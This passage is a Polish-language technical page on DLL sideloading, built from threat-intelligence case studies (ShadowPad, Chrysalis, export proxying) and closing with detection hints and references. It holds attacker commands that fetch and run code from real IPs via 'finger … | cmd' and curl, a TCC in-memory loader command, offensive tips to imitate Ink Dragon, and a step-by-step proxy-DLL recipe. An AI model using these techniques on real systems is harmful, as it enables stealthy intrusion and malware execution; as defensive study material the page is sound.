## <span class="translation-source-anchor" id="signed-triads--encrypted-payloads-shadowpad-case-study"></span>Podpisane triady + zaszyfrowane ładunki (studium przypadku ShadowPad)

Check Point opisał, jak Ink Dragon wdraża ShadowPad, używając **trójki plików** , aby upodobnić się do legalnego oprogramowania, a jednocześnie przechowywać główny ładunek w postaci zaszyfrowanej na dysku:<sup>[[12]](#references)</sup>

1. **Podpisany plik EXE hosta** – nadużywane są programy takich dostawców jak AMD, Realtek czy NVIDIA (`vncutil64.exe`, `ApplicationLogs.exe`, `msedge_proxyLog.exe`). Atakujący zmieniają nazwę pliku wykonywalnego, aby przypominał plik binarny systemu Windows (na przykład `conhost.exe`), ale podpis Authenticode pozostaje ważny.
2. **Złośliwa biblioteka DLL ładująca** – umieszczana obok pliku EXE pod oczekiwaną nazwą (`vncutil64loc.dll`, `atiadlxy.dll`, `msedge_proxyLogLOC.dll`). DLL to zazwyczaj plik binarny MFC zaciemniony za pomocą frameworka ScatterBrain; jego jedynym zadaniem jest znalezienie zaszyfrowanego bloba, odszyfrowanie go i odtworzeniowe załadowanie ShadowPad.
3. **Zaszyfrowany blob ładunku** – często przechowywany jako `<name>.tmp` w tym samym katalogu. Po zmapowaniu odszyfrowanego ładunku do pamięci moduł ładujący usuwa plik TMP, aby zniszczyć ślady kryminalistyczne.

Uwagi dotyczące taktyk:

* Zmiana nazwy podpisanego pliku EXE (przy zachowaniu oryginalnej wartości `OriginalFileName` w nagłówku PE) pozwala mu podszywać się pod plik binarny systemu Windows, zachowując jednocześnie podpis dostawcy. Warto więc naśladować praktykę Ink Dragon polegającą na umieszczaniu plików przypominających `conhost.exe`, które w rzeczywistości są narzędziami AMD/NVIDIA.
* Ponieważ plik wykonywalny pozostaje zaufany, większość mechanizmów kontroli list dozwolonych wymaga jedynie umieszczenia złośliwej biblioteki DLL obok niego. Skoncentruj się na dostosowaniu biblioteki DLL ładującej; podpisany plik nadrzędny zazwyczaj może działać bez zmian.
* Deszyfrator ShadowPad oczekuje, że blob TMP będzie znajdował się obok modułu ładującego i będzie zapisywalny, aby po zmapowaniu można było wyzerować plik. Pozostaw katalog z prawem zapisu do czasu załadowania ładunku; po umieszczeniu go w pamięci plik TMP można bezpiecznie usunąć ze względów OPSEC.

## <span class="translation-source-anchor" id="payload-embedded-in-a-modified-side-loading-host"></span>Ładunek osadzony w zmodyfikowanym hoście używanym do bocznego ładowania

W przeciwieństwie do układu bocznego ładowania z osobnym zaszyfrowanym plikiem binarnym, ten wariant przechowuje kod powłoki zaszyfrowany operacją XOR **wewnątrz zmodyfikowanego pliku wykonywalnego hosta**. Gdy plik wykonywalny ładuje bocznie sąsiednią bibliotekę DLL loadera, biblioteka DLL odczytuje i odszyfrowuje osadzony etap, a następnie uruchamia go w pamięci. Wymagane są oba pliki: zastąpienie zmodyfikowanego pliku wykonywalnego niezmodyfikowaną kopią usuwa osadzony etap. Nie zakładaj, że host zachowuje oryginalny podpis lub skrót.<sup>[[37]](#references)</sup>

## <span class="translation-source-anchor" id="lolbas-stager--staged-archive-sideloading-chain-finger--tarcurl--wmi"></span>Łańcuch sideloadingu: stager LOLBAS + archiwum etapowe (finger → tar/curl → WMI)

Operatorzy łączą sideloading bibliotek DLL z LOLBAS, dzięki czemu jedynym własnym artefaktem na dysku jest złośliwa biblioteka DLL umieszczona obok zaufanego pliku EXE:<sup>[[1]](#references)</sup>

- **Moduł ładujący polecenia zdalne (Finger):** Ukryty PowerShell uruchamia `cmd.exe /c`, pobiera polecenia z serwera Finger i przekazuje je potokiem do `cmd`:

  ```powershell
  powershell.exe Start-Process cmd -ArgumentList '/c finger Galo@91.193.19.108 | cmd' -WindowStyle Hidden
  ```
  - `finger user@host` pobiera tekst przez TCP/79; `| cmd` wykonuje odpowiedź serwera, umożliwiając operatorom zmianę kolejnego etapu po stronie serwera.

- **Pobieranie i rozpakowywanie za pomocą wbudowanych narzędzi:** Pobierz archiwum z nieszkodliwym rozszerzeniem, rozpakuj je i umieść cel sideloadingu oraz bibliotekę DLL w losowym folderze `%LocalAppData%`:

  ```powershell
  $base = "$Env:LocalAppData"; $dir = Join-Path $base (Get-Random); curl -s -L -o "$dir.pdf" 79.141.172.212/tcp; mkdir "$dir"; tar -xf "$dir.pdf" -C "$dir"; $exe = "$dir\intelbq.exe"
  ```
  - `curl -s -L` ukrywa postęp i podąża za przekierowaniami; `tar -xf` korzysta z wbudowanego w system Windows narzędzia tar.

- **Uruchamianie przez WMI/CIM:** Uruchom plik EXE za pomocą WMI, aby telemetria wykazała proces utworzony przez CIM podczas ładowania umieszczonej obok biblioteki DLL:

  ```powershell
  Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine = "`"$exe`""}
  ```
  - Działa z plikami binarnymi, które preferują lokalne biblioteki DLL (np. `intelbq.exe`, `nearby_share.exe`); ładunek (np. Remcos) działa pod zaufaną nazwą.

- **Wykrywanie:** Generuj alerty dotyczące `forfiles`, gdy jednocześnie występują opcje `/p`, `/m` i `/c`; poza skryptami administracyjnymi zdarza się to rzadko.


## <span class="translation-source-anchor" id="case-study-nsis-dropper--bitdefender-submission-wizard-sideload-chrysalis"></span>Studium przypadku: dropper NSIS + sideloading Bitdefender Submission Wizard (Chrysalis)

W niedawnym ataku Lotus Blossom nadużyto zaufanego łańcucha aktualizacji, aby dostarczyć dropper spakowany za pomocą NSIS, który przygotował sideloading biblioteki DLL oraz ładunki działające w całości w pamięci.<sup>[[13]](#references)</sup>

Przebieg taktyki
- `update.exe` (NSIS) tworzy katalog `%AppData%\Bluetooth`, oznacza go jako **UKRYTY**, umieszcza w nim plik Bitdefender Submission Wizard ze zmienioną nazwą `BluetoothService.exe`, złośliwy plik `log.dll` i zaszyfrowany blob `BluetoothService`, a następnie uruchamia plik EXE.
- Host EXE importuje `log.dll` i wywołuje `LogInit`/`LogWrite`. `LogInit` wczytuje obiekt do pamięci za pomocą mmap; `LogWrite` odszyfrowuje go niestandardowym strumieniem opartym na LCG (stałe **0x19660D** / **0x3C6EF35F**, materiał klucza pochodzący z wcześniejszego skrótu), nadpisuje bufor jawnym kodem powłoki, zwalnia pamięć tymczasową i wykonuje skok do niego.
- Aby uniknąć IAT, program ładujący rozwiązuje nazwy API, haszując nazwy eksportów za pomocą **podstawy FNV-1a 0x811C9DC5 + liczby pierwszej 0x1000193**, a następnie stosując funkcję mieszającą w stylu Murmura (**0x85EBCA6B**) i porównując wyniki z haszami docelowymi z solą.

Główny kod powłoki (Chrysalis)
- Odszyfrowuje główny moduł przypominający PE, wykonując przez pięć przebiegów operacje dodawania/XOR/odejmowania z kluczem `gQ2JR&9;`, a następnie dynamicznie ładuje `Kernel32.dll` → `GetProcAddress`, aby dokończyć rozwiązywanie importów.
- Odtwarza nazwy DLL w czasie działania za pomocą transformacji obracania bitów/XOR stosowanych do poszczególnych znaków, a następnie ładuje `oleaut32`, `advapi32`, `shlwapi`, `user32`, `wininet`, `ole32`, `shell32`.
- Używa drugiego mechanizmu rozwiązywania nazw, który przechodzi po **PEB → InMemoryOrderModuleList**, analizuje każdą tabelę eksportów w blokach 4-bajtowych z mieszaniem w stylu Murmura i korzysta z `GetProcAddress` tylko wtedy, gdy nie znajdzie pasującego skrótu.

Osadzona konfiguracja i C2
- Konfiguracja znajduje się w upuszczonym pliku `BluetoothService` pod **offsetem 0x30808** (rozmiar **0x980**) i jest odszyfrowywana algorytmem RC4 za pomocą klucza `qwhvb^435h&*7`, ujawniając adres URL C2 i User-Agent.
- Sygnały kontrolne tworzą rozdzielony kropkami profil hosta, poprzedzają go tagiem `4Q`, a następnie szyfrują algorytmem RC4 przy użyciu klucza `vAuig34%^325hGV` przed wywołaniem `HttpSendRequestA` przez HTTPS. Odpowiedzi są odszyfrowywane algorytmem RC4 i kierowane na podstawie przełącznika tagów (`4T` powłoka, `4V` uruchomienie procesu, `4W/4X` zapis pliku, `4Y` odczyt/eksfiltracja, `4\\` odinstalowanie, `4` wyliczanie dysków/plików oraz przypadki transferu porcjami).
- Tryb wykonywania zależy od argumentów CLI: brak argumentów = instalacja mechanizmu trwałości (usługa/klucz Run) wskazującego na `-i`; `-i` ponownie uruchamia program z `-k`; `-k` pomija instalację i uruchamia payload.

Zaobserwowano alternatywny program ładujący
- W ramach tego samego włamania wdrożono Tiny C Compiler i uruchomiono `svchost.exe -nostdlib -run conf.c` z lokalizacji `C:\ProgramData\USOShared\`, z plikiem `libtcc.dll` obok. Dostarczony przez atakującego kod źródłowy C zawierał osadzony kod powłoki, został skompilowany i uruchomiony w pamięci, bez zapisywania pliku PE na dysku. Odtwórz to za pomocą:

```cmd
C:\ProgramData\USOShared\tcc.exe -nostdlib -run conf.c
```

- Ten etap kompilacji i uruchomienia oparty na TCC importował w czasie działania `Wininet.dll` i pobierał kod powłoki drugiego etapu z zakodowanego na stałe adresu URL, zapewniając elastyczny program ładujący podszywający się pod uruchomienie kompilatora.

## <span class="translation-source-anchor" id="signed-host-sideloading-with-export-proxying--host-thread-parking"></span>Sideloading przez podpisany program hosta z proxy’owaniem eksportów i wstrzymywaniem wątku hosta

Niektóre łańcuchy sideloadingu DLL uwzględniają **zapewnianie stabilności** , aby legalny host pozostał aktywny wystarczająco długo, by bez problemów załadować kolejne etapy, zamiast ulec awarii po załadowaniu złośliwej DLL.<sup>[[11]](#references)</sup>

Zaobserwowany schemat
- Umieść zaufany plik EXE obok złośliwej DLL, używając oczekiwanej nazwy zależności, na przykład `version.dll`.
- Złośliwa DLL **proxy’uje wszystkie oczekiwane eksporty** do prawdziwej systemowej DLL (na przykład `%SystemRoot%\\System32\\version.dll`), dzięki czemu rozwiązywanie importów nadal działa, a proces hosta zachowuje sprawność.
- Po załadowaniu złośliwa DLL **modyfikuje punkt wejścia hosta** , tak aby główny wątek trafiał do nieskończonej pętli `Sleep`, zamiast kończyć działanie lub wykonywać ścieżki kodu, które zakończyłyby proces.
- Nowy wątek wykonuje właściwe złośliwe działania: odszyfrowuje nazwę lub ścieżkę DLL kolejnego etapu (często stosuje się RC4/XOR), a następnie uruchamia ją za pomocą `LoadLibrary`.

Dlaczego to ważne
- Standardowe proxy’owanie DLL zachowuje zgodność API, ale nie gwarantuje, że host pozostanie aktywny wystarczająco długo, aby załadować kolejne etapy.
- Uśpienie głównego wątku za pomocą `Sleep(INFINITE)` to prosty sposób na utrzymanie procesu z podpisem w pamięci, podczas gdy program ładujący odszyfrowuje dane, przygotowuje je lub inicjuje połączenie sieciowe w wątku roboczym.
- Poszukiwanie wyłącznie podejrzanego `DllMain` pozwala przeoczyć ten wzorzec, jeśli interesujące działanie następuje po zmodyfikowaniu punktu wejścia procesu hosta i uruchomieniu wątku pomocniczego.

Minimalny przebieg
1. Skopiuj podpisany plik EXE hosta i ustal, którą bibliotekę DLL ładuje z lokalnego katalogu.
2. Utwórz proxy DLL eksportującą te same funkcje i przekazującą wywołania do prawidłowej biblioteki DLL.
3. W funkcji `DllMain(DLL_PROCESS_ATTACH)` utwórz wątek roboczy.
4. Z tego wątku zmodyfikuj punkt wejścia hosta lub procedurę uruchomieniową głównego wątku tak, aby wykonywała pętlę z `Sleep`.
5. Odszyfruj nazwę/konfigurację biblioteki DLL kolejnego etapu i wywołaj `LoadLibrary` albo ręcznie zmapuj ładunek.

Wskazówki dla obrońców
- Podpisane procesy ładujące `version.dll` lub podobne, powszechnie używane biblioteki z własnego katalogu aplikacji zamiast z `System32`.
- Modyfikacje pamięci w punkcie wejścia procesu krótko po załadowaniu obrazu, zwłaszcza przekierowane skoki/wywołania do `Sleep`/`SleepEx`.
- Wątki tworzone przez proxy DLL, które natychmiast wywołują `LoadLibrary` dla drugiej biblioteki DLL o odszyfrowanej nazwie.
- Proxy DLL eksportujące pełny zestaw funkcji, umieszczane obok plików wykonywalnych dostawców w zapisywalnych katalogach tymczasowych, takich jak `ProgramData`, `%TEMP%` lub ścieżki rozpakowanych archiwów.

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Red Canary – informacje analityczne: styczeń 2026 r.](https://redcanary.com/blog/threat-intelligence/intelligence-insights-january-2026/)
- [2] [CVE-2025-1729 — eskalacja uprawnień za pomocą TPQMAssistant.exe](https://trustedsec.com/blog/cve-2025-1729-privilege-escalation-using-tpqmassistant-exe)
- [3] [Microsoft Store — TPQM Assistant UWP](https://apps.microsoft.com/detail/9mz08jf4t3ng)
- [4] [Pranay Bafna — TCAPT: przejęcie biblioteki DLL](https://medium.com/@pranaybafna/tcapt-dll-hijacking-888d181ede8e)
- [5] [cocomelonc — przejęcie biblioteki DLL w systemie Windows. Prosty przykład w C.](https://cocomelonc.github.io/pentest/2021/09/24/dll-hijacking-1.html)
- [6] [Check Point Research — Nimbus Manticore wdraża nowe złośliwe oprogramowanie wymierzone w Europę](https://research.checkpoint.com/2025/nimbus-manticore-deploys-new-malware-targeting-europe/)
- [7] [TrustedSec — Hack-cessibility: gdy przejęcia bibliotek DLL dotyczą pomocników systemu Windows](https://trustedsec.com/blog/hack-cessibility-when-dll-hijacks-meet-windows-helpers)
- [8] [PoC — api0cradle/Narrator-dll](https://github.com/api0cradle/Narrator-dll)
- [9] [Monitor procesów Sysinternals](https://learn.microsoft.com/sysinternals/downloads/procmon)
- [10] [Unit 42 — Cyfrowi sobowtórzy: anatomia ewoluujących kampanii podszywania się, rozpowszechniających Gh0st RAT](https://unit42.paloaltonetworks.com/impersonation-campaigns-deliver-gh0st-rat/)
- [11] [Unit 42 — Zbieżne interesy: analiza klastrów zagrożeń wymierzonych w rząd państwa Azji Południowo-Wschodniej](https://unit42.paloaltonetworks.com/espionage-campaigns-target-se-asian-government-org/)
- [12] [Check Point Research – Wewnątrz Ink Dragon: ujawnienie sieci przekaźnikowej i wewnętrznego działania skrytej operacji ofensywnej](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [13] [Rapid7 – Backdoor Chrysalis: szczegółowa analiza zestawu narzędzi Lotus Blossom](https://www.rapid7.com/blog/post/tr-chrysalis-backdoor-dive-into-lotus-blossoms-toolkit)
- [14] [0xdf – HTB Bruno: łańcuch ZipSlip → przejęcie biblioteki DLL](https://0xdf.gitlab.io/2026/02/24/htb-bruno.html)
- [15] [Unit 42 – Śledzenie kampanii szpiegowskich z 2026 r. prowadzonych przez irańską grupę APT Screening Serpens](https://unit42.paloaltonetworks.com/tracking-iran-apt-screening-serpens/)
- [16] [Microsoft Learn – element `<appDomainManagerAssembly>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagerassembly-element)
- [17] [Microsoft Learn – element `<appDomainManagerType>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagertype-element)
- [18] [Microsoft Learn – element `<probing>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/probing-element)
- [19] [Microsoft Learn – element `<bypassTrustedAppStrongNames>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/bypasstrustedappstrongnames-element)
- [20] [Microsoft Learn – element `<publisherPolicy>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/publisherpolicy-element)
- [21] [Microsoft Learn – element `<requiredRuntime>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/startup/requiredruntime-element)
- [22] [Check Point Research – Szybcy i wściekli: działania Nimbus Manticore podczas konfliktu irańskiego](https://research.checkpoint.com/2026/fast-and-furious-nimbus-manticore-operations-during-the-iranian-conflict/)
- [23] [Microsoft Learn – akcje zadań](https://learn.microsoft.com/en-us/windows/win32/taskschd/task-actions)
- [24] [MITRE ATT&CK – T1574.014 AppDomainManager](https://attack.mitre.org/techniques/T1574/014/)
- [25] [Unit 42 – CL-STA-1062 atakuje rządy i infrastrukturę krytyczną w Azji Południowo-Wschodniej](https://unit42.paloaltonetworks.com/cl-sta-1062-tinyrct-backdoor/)
- [26] [Elastic Security Labs – Odtwarzanie i wykrywanie przejmowania kolejności wyszukiwania bibliotek DLL w systemie Windows za pomocą Elastic Defend 9.5.0](https://www.elastic.co/security-labs/threat-command/dll-search-order-hijacking-elastic-defend)
- [27] [Microsoft Learn – Tworzenie bibliotek natywnych za pomocą Native AOT](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/libraries)
- [28] [Microsoft Learn – Eksporty natywne za pomocą Native AOT](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/interop#native-exports)
- [29] [Microsoft Learn – ModuleInitializerAttribute](https://learn.microsoft.com/en-us/dotnet/api/system.runtime.compilerservices.moduleinitializerattribute?view=net-7.0)
- [30] [Microsoft Learn – kolejność wyszukiwania biblioteki DLL](https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order)
- [31] [Microsoft Learn – format PE](https://learn.microsoft.com/en-us/windows/win32/debug/pe-format)
- [32] [FortiGuard Labs – Odkrycie wariantu SectopRAT osadzonego w legalnym oprogramowaniu](https://www.fortinet.com/blog/threat-research/uncovering-a-sectoprat-variant-embedded-in-legitimate-software)
- [33] [Mandiant – Kradzież LIGHTSHOW (część pierwsza)](https://cloud.google.com/blog/topics/threat-intelligence/lightshow-north-korea-unc2970/)
- [34] [Kaspersky Securelist – Operacja FlashHole](https://securelist.com/lazarus-operation-flashhole/121541/)
- [35] [Kaspersky Securelist – framework ładowania .NET oparty na XAML NetamLoader](https://securelist.com/netamloader/121676)
- [36] [ESET Research – SlippyNunchucks przejmuje mechanizm promocji marki metody wprowadzania Sogou](https://welivesecurity.com/en/eset-research/slippynunchucks-hijacks-sogou-input-methods-brand-promotion-mechanism-to-distribute-malware)
- [37] [Jednostka 42 – QUIC i Covert: nowe RAT-y oparte na HTTP/3 atakują rządy Azji Południowo-Wschodniej](https://unit42.paloaltonetworks.com/custom-rats-target-southeast-asia-governments)
